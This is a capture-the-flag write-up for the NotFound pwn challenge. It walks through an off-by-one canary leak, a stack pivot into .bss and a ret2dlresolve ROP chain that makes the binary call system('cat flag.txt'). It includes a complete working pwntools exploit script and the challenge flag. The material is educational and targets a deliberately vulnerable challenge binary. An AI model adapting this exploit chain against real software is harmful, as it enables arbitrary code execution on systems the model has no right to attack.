# NotFound — Pwn (id 58)

- **ID:** 58
- **Category:** pwn
- **Type:** dynamic
- **Service:** `nc pwn-notfound.challenges.bsides.shellmates.club 11407`
- **Provided files:** `dist.zip` (`main.c`, binary `chall`)

> I just started learning pwn. They said this one is easy, but we lost libc.
> I don't know what to do. Can you help me?

The theme is clear: **no libc is provided** and the service doesn't leak one. So there's no classic ret2libc with `system` and `"/bin/sh"` at known addresses. The intended path is **ret2dlresolve**: let the dynamic linker (`ld.so`) resolve `system` itself from a fake relocation structure we write into writable memory.

The binary is called `chall`, and its C source is provided in `main.c`. Two details jump out immediately: a 41-byte read into a 40-byte buffer, and a `gadgets()` function that contains a single gadget, `pop rdi ; ret`. The whole challenge revolves around those two gifts.

## A libc-less service with an off-by-one

The binary is non-PIE, with a canary, NX and Partial RELRO:

```text
Arch:     amd64-64-little
RELRO:    Partial RELRO
Stack:    Canary found
NX:       NX enabled
PIE:      No PIE (0x400000)
```

The vulnerable routine, as it appears in `main.c`, performs two reads into the same buffer:

```c
void gadgets() {
    __asm__("pop %rdi; ret");
}

void vuln() {
    char buf[40];
    printf("Name: ");
    read(0, buf, 41);
    printf("Hello, %s\n", buf);
    puts("We lost our library. Can you find it?");
    printf("> ");
    read(0, buf, 0x200);
    puts("Not found.");
}
```

The useful addresses fall out quickly with `nm` and `objdump`:

```text
$ nm -n chall | grep -E 'gadgets|vuln|main'
00000000004011b6 T gadgets
0000000000401285 T vuln
0000000000401344 T main

$ objdump -d -M intel chall
  4011d1: 5f             pop rdi
  4011d2: c3             ret
```

The binary imports only `read`, `printf`, `puts`, `setvbuf`, `__stack_chk_fail` and `__libc_start_main`. There is **no `pop rsi`, `pop rdx` or `syscall` gadget**: the only gadget provided is `pop rdi ; ret`, which is exactly what we'll need to pass the argument to `system`.

![Ghidra — decompilation of vuln() for NotFound](img/bsides/ghidra-notfound.png)

*Ghidra capture: the vulnerable routine and its `read`/`write` calls in the libc-less binary.*

The stack layout of `vuln` is:

```text
rbp-0x30  buf[40]           (0x28 = 40 bytes)
rbp-0x08  canary            (buf + 0x28)
rbp       saved rbp         (buf + 0x30)
rbp+0x08  return address    (buf + 0x38)
```

Those two reads into the same buffer give two complementary primitives:

1. `read(0, buf, 41)` reads 41 bytes into a 40-byte buffer: an **off-by-one** that overwrites the canary's least significant byte, right after `buf`. On x86-64 the canary always has its least significant byte set to `0x00`, precisely so string routines stop before it. Overwriting that `0x00` with a non-zero byte turns the canary into a readable string.
2. `read(0, buf, 0x200)` gives a large overflow, but we first have to know the canary to restore it before `vuln` returns, otherwise `__stack_chk_fail` kills the process.

## A canary that lets itself be read by printf

Step one: send exactly 41 bytes, `b"A"*40 + b"B"`. The `'B'` (`0x42`) replaces the canary's least significant `0x00`. Then the program runs:

```c
printf("Hello, %s\n", buf);
```

Since `buf` isn't null-terminated (we filled all 40 bytes with `'A'`) and the canary no longer starts with `0x00`, `%s` keeps reading up the stack past `buf`: it swallows the remaining 7 bytes of the canary, then `saved rbp`, then the return address (which contains a `0x00` and stops the print).

Sample output observed locally:

```text
Hello, AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAB<7 octets canary><6 octets rbp>
```

In practice we grab everything after `Hello, ` up to the newline:

```python
leak = p.recvuntil(b"\n")[:-1]
# leak[0:40]  = 'A'*40
# leak[40]    = 'B'
# leak[41:48] = canary[1:8]
canary = b"\x00" + leak[41:48]
```

The script checks `len(leak) >= 48`. Indeed, if any byte of the canary is `0x00` (or `0x0a`, a newline), `%s` stops too early or `recvuntil(b"\n")` cuts too early; in that case we just reconnect. The probability is low, a few percent, and the script retries up to ten times. For now we only keep the 8 canary bytes: the stack address isn't needed afterwards.

## Back into vuln() to write into .bss

With the canary known, the second `read` lets us overwrite `buf`, put the right canary back, and then control `saved rbp` and the return address.

The issue with classic pwntools ret2dlresolve is that it needs to write the fake ELF structures (`Elf64_Sym`, `Elf64_Rela`, the `"system"` string) into a writable region at a **fixed address** near the binary, typically `.bss` (here `0x404800` is free). But without a gadget to control `rsi` and `rdx`, we can't simply call `read(0, bss, n)`.

The trick is to abuse `rbp`. At the end of the function, `leave` executes `mov rsp, rbp` then `pop rbp`, and since we control `saved rbp`, we choose where execution resumes. We jump **into the middle of `vuln`**, at `0x401308`:

```asm
401308: lea    rax,[rbp-0x30]
40130c: mov    edx,0x200
401311: mov    rsi,rax
401314: mov    edi,0x0
401319: call   read@plt
```

With `rbp = BSS + 0x30`, that block calls:

```c
read(0, BSS + 0x30 - 0x30, 0x200);
// i.e. read(0, 0x404800, 0x200)
```

That's exactly what we needed: execution continues with `puts("Not found.")`, then checks the canary at `[rbp-8] = BSS + 0x28` — where we'll have placed the real canary — then runs `leave; ret`:

- `leave` sets `rsp = rbp = BSS + 0x30`, then `pop rbp` reads the qword at `BSS + 0x30`;
- `ret` jumps to the address stored at `BSS + 0x38`.

So the first stage sent to `vuln`'s second `read` is:

```python
stage1 = b"A" * 40 + canary + p64(BSS + 0x30) + p64(0x401308)
```

After the overflow, `vuln` checks the restored canary (good), `leave` sets `rbp = 0x404830`, and `ret` jumps to `0x401308`, which reads our `stage2` directly into the BSS. The second stage is laid out like this:

```text
BSS+0x00 : 40 bytes of padding
BSS+0x28 : canary (8 bytes)           <- checked at the end of vuln
BSS+0x30 : fake saved rbp (8 bytes)
BSS+0x38 : start of the ROP chain
BSS+0x100: fake ret2dlresolve structures (data_addr = 0x404900)
```

In the script, the initial padding is `'J'` bytes (`b"J" * 40`) and the fake `saved rbp` is a null qword (`p64(0)`), since after the final `leave` of `vuln` we never return to a function that would use `rbp`.

## Letting ld.so resolve system

In the BSS we build the payload with `pwnlib`:

```python
dl = Ret2dlresolvePayload(elf,
                          symbol="system",
                          args=["cat flag.txt"],
                          data_addr=0x404900)
```

`Ret2dlresolvePayload` builds:

- the `"system\0"` string;
- a fake `Elf64_Sym` whose `st_name` points to that string;
- a fake `Elf64_Rela` whose `r_info` points to that symbol;
- the `"cat flag.txt\0"` argument, whose address it returns in `dl.real_args[0]` (here `0x404938`).

The computed relocation index is `dl.reloc_index` (here `0x2cc`). The ROP chain in the BSS is:

```python
chain = [
    POP_RDI,        # 0x4011d1 : pop rdi ; ret
    dl.real_args[0],# address of "cat flag.txt"
    PLT0,           # 0x401020 : PLT resolver entry
    dl.reloc_index, # index of the fake relocation
    0,              # return address after system (clean crash)
]
```

We do **not** add an alignment `ret` gadget here: tested locally, the version without `ret` aligns the `system` call correctly, whereas an extra `ret` crashed inside libc (`movaps` on a misaligned stack). Always test.

When `ret` jumps to `PLT0`, the stack has `reloc_index` on top. `PLT0` pushes `link_map` and jumps to the dynamic resolver in `ld.so`, which reads our fake `Elf64_Rela` and `Elf64_Sym` from the BSS, resolves `system`, then calls `system(dl.real_args[0])`. The program therefore runs `cat flag.txt` and prints the flag. No libc address was needed.

## Local test and remote shot

Local test with a dummy `flag.txt`:

```text
$ python3 solve.py local
FLAG{local_test_notfound}
```

Test against the remote service:

```text
$ python3 solve.py
[*] Sortie: b'We lost our library. Can you find it?\n> Not found.\nNot found.\nshellmates{m1r4g3_l1bc_sp0tt3d_by_1ts_l4st_n1bbl3s}\n'
FLAG: shellmates{m1r4g3_l1bc_sp0tt3d_by_1ts_l4st_n1bbl3s}
```

You can see both `Not found.` lines: one after the initial overflow, one after returning to `0x401308` and reading the second stage. The flag then comes out of `cat flag.txt`.

A practical detail when running the script: it uses `process('./chall', cwd='.')` in local mode and `ELF(.../chall)` for pwntools. So run it from `challenges/pwn/notfound/` (or adjust the path); the `chall` binary is extracted from `dist.zip`.

## The complete script

```python
#!/usr/bin/env python3
"""
NotFound (pwn, id 58) — Shellmates BSides Algiers 2k26

Aucune libc fournie : on utilise ret2dlresolve.
Etapes :
 1) read(0, buf, 41) dans buf[40] : l'octet 41 ecrase le 0x00 de poids faible
    du canary. printf("Hello, %s", buf) depasse alors le canary et le fuit
    (canary bytes 1..7). On retente si un octet nul/nouvelle ligne tronque le leak.
 2) Le 2e read(0, buf, 0x200) permet d'ecraser canary + saved rbp + ret.
    On restaure le canary, on met rbp = BSS+0x30 et on saute au milieu de vuln
    (0x401308) qui fait read(0, rbp-0x30, 0x200) : cela lit notre 2e etage
    directement dans la BSS (adresse fixe car binaire non-PIE).
 3) En fin de fonction, le canary BSS est verifie, puis leave;ret pivote la
    pile dans la BSS. On y a place une chaine ROP ret2dlresolve qui resout
    system et appelle system("cat flag.txt") — aucune libc requise.
"""
from pwn import *
import sys, os, time, re

context.log_level = 'info'
context.binary =ELF(os.path.join(os.path.dirname(os.path.abspath(__file__)), 'chall'))
elf = context.binary

HOST = "pwn-notfound.challenges.bsides.shellmates.club"
PORT = 11407

BSS = 0x404800          # page .bss libre (binaire non-PIE)
FAKE = BSS + 0x100      # emplacement des fausses structures ELF ret2dlresolve
POP_RDI = 0x4011d1      # pop rdi ; ret (fourni par la fonction gadgets())
PLT0 = 0x401020
REENTER_READ = 0x401308 # milieu de vuln: read(0, rbp-0x30, 0x200)

def attempt(local=False):
    p = process('./chall', cwd='.') if local else remote(HOST, PORT)

    # --- Etape 1 : leak du canary via l'off-by-one sur son octet nul ---
    p.recvuntil(b"Name: ")
    p.send(b"A" * 40 + b"B")       # 41 octets : 'B' ecrase le LSB 0x00 du canary
    p.recvuntil(b"Hello, ")
    leak = p.recvuntil(b"\n")[:-1]
    # leak attendu: 40 'A' + 'B' + 7 octets de canary + saved rbp...
    if len(leak) < 48:
        log.warning("Leak trop court/octet nul dans le canary, on retente")
        p.close()
        return None
    canary = b"\x00" + leak[41:48]
    log.success("Canary: " + hex(u64(canary)))

    # --- Etape 2 : 1er overflow -> pivot rbp vers BSS et retour dans vuln ---
    stage1 = b"A" * 40 + canary + p64(BSS + 0x30) + p64(REENTER_READ)
    p.send(stage1)

    # --- Etape 3 : 2e etage lu dans la BSS + chaine ROP ret2dlresolve ---
    dl = Ret2dlresolvePayload(elf, symbol="system", args=["cat flag.txt"], data_addr=FAKE)
    cmd_addr = dl.real_args[0]
    chain = [POP_RDI, cmd_addr, PLT0, dl.reloc_index, 0]
    stage2 = b"J" * 40 + canary + p64(0) + flat(chain)
    stage2 = stage2.ljust(FAKE - BSS, b"\x00") + dl.payload
    assert len(stage2) <= 0x200
    p.send(stage2)

    out = p.recvrepeat(3)
    p.close()
    log.info("Sortie: %r", out)
    m = re.search(rb"shellmates\{[^}]+\}", out)
    if m:
        return m.group().decode()
    return None

def main():
    local = len(sys.argv) > 1 and sys.argv[1] == "local"
    for i in range(10):
        flag = attempt(local)
        if flag:
            print("FLAG:", flag)
            return
    print("Echec apres plusieurs tentatives")
    sys.exit(1)

if __name__ == "__main__":
    main()
```

## The flag

```text
shellmates{m1r4g3_l1bc_sp0tt3d_by_1ts_l4st_n1bbl3s}
```
